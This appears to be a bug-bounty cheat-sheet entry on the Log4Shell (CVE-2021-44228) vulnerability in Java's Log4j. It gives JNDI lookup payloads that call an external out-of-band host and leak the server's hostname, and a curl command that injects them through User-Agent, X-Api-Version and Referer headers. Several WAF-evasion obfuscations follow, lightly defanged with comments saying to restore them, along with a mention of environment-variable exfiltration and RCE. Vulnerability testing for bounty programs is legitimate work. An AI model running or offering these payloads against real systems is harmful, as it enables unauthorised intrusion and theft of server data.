### Log4Shell — Log4j JNDI (CVE-2021-44228)

**Fingerprint:** any Java app that logs user input — User-Agent, `X-Api-Version`, `Referer`, username fields, search boxes. No version banner needed; spray the marker and watch for a callback.

```bash
# Detection — OAST DNS/LDAP callback. Use interactsh-client / Burp Collaborator for OAST.
PAYLOAD='${jndi[:]ldap://${hostName}.OAST_ID.oast.site/a}'   # ganti [:] jadi : sebelum probe. ${hostName} menandai host yang callback
curl -s "https://target.com/" \
  -H "User-Agent: $PAYLOAD" -H "X-Api-Version: $PAYLOAD" -H "Referer: $PAYLOAD"
# WAF-evasion variants if the literal is filtered:
# ${${::-j}ndi[:]${::-l}${::-d}${::-a}${::-p}://x.oast.site/a}
# Payload lookup obfuscation — gabungkan dua baris berikut tanpa spasi sebelum dipakai:
# ${${lower:j}ndi[:]
# ${lower:l}${lower:d}a${lower:p}://x.oast.site/a}
# ${jndi[:]dns://x.oast.site/a}   (DNS-only — ganti [:] jadi : sebelum probe)
```

> **Submittable:** an OAST hit you control proving server-side JNDI lookup (the `${hostName}`/`${env:...}` exfil variant strengthens it by leaking real data). DNS-only callback = Medium; full LDAP-gadget RCE = Critical. **N/A:** no callback (target patched or not logging that sink).

---

